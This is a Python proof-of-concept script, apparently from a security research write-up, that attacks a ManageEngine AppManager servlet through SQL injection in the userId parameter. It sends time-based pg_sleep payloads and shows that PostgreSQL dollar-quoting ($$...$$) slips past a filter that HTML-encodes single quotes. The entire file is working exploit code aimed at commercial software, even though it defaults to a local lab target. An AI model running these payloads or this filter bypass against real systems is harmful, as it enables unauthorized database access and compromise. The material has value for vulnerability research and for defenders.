#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Minh hoa lop chan HTML-encoding trong bai "How Houdini Escapes".

Mot payload dung nhay don bi doi thanh &#39; truoc khi den PostgreSQL nen
khong the tao string literal. Dollar-quoted $$...$$ khong bi anh huong.

Chay:
    python ManageEngine/linux/poc/me_quote_bypass.py --delay 2
Sau do xem log DB de thay &#39; trong statement (lab_run logs).
"""

import argparse
import time

import httpx


ENDPOINT = "/servlet/AMUserResourcesSyncServlet"


def send(client, endpoint, userId):
    start = time.monotonic()
    response = client.get(
        endpoint, params={"ForMasRange": "1", "userId": userId}
    )
    return response, time.monotonic() - start


def main():
    parser = argparse.ArgumentParser(description="Quote filtering vs dollar quoting")
    parser.add_argument("-t", "--target", default="https://127.0.0.1:8443")
    parser.add_argument("--delay", type=int, default=2)
    parser.add_argument("--proxy")
    args = parser.parse_args()

    endpoint = args.target.rstrip("/") + ENDPOINT
    with httpx.Client(
        verify=False, timeout=args.delay + 15, proxy=args.proxy
    ) as client:
        quoted = (
            "1;SELECT case when 'a'='a' then pg_sleep(%d) end;--" % args.delay
        )
        dollar = (
            "1;SELECT case when $$a$$=$$a$$ then pg_sleep(%d) end;--" % args.delay
        )

        _, blocked_time = send(client, endpoint, quoted)
        r2, dollar_time = send(client, endpoint, dollar)

    print("[1] Single-quoted payload:")
    print(f"    userId = {quoted}")
    print(f"    elapsed = {blocked_time:.2f}s (single quote becomes &#39; in SQL)")
    print("[2] Dollar-quoted payload:")
    print(f"    userId = {dollar}")
    print(f"    elapsed = {dollar_time:.2f}s; HTTP {r2.status_code}")

    if blocked_time < args.delay and dollar_time >= args.delay * 0.8:
        print("[+] Quote restriction confirmed; $$...$$ bypass works.")
        print("[i] DB log: /opt/ME/AppManager12/working/pgsql/data/amdb/pgsql_log/")
        return 0

    print("[-] Unexpected timing; check the lab and database logs.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
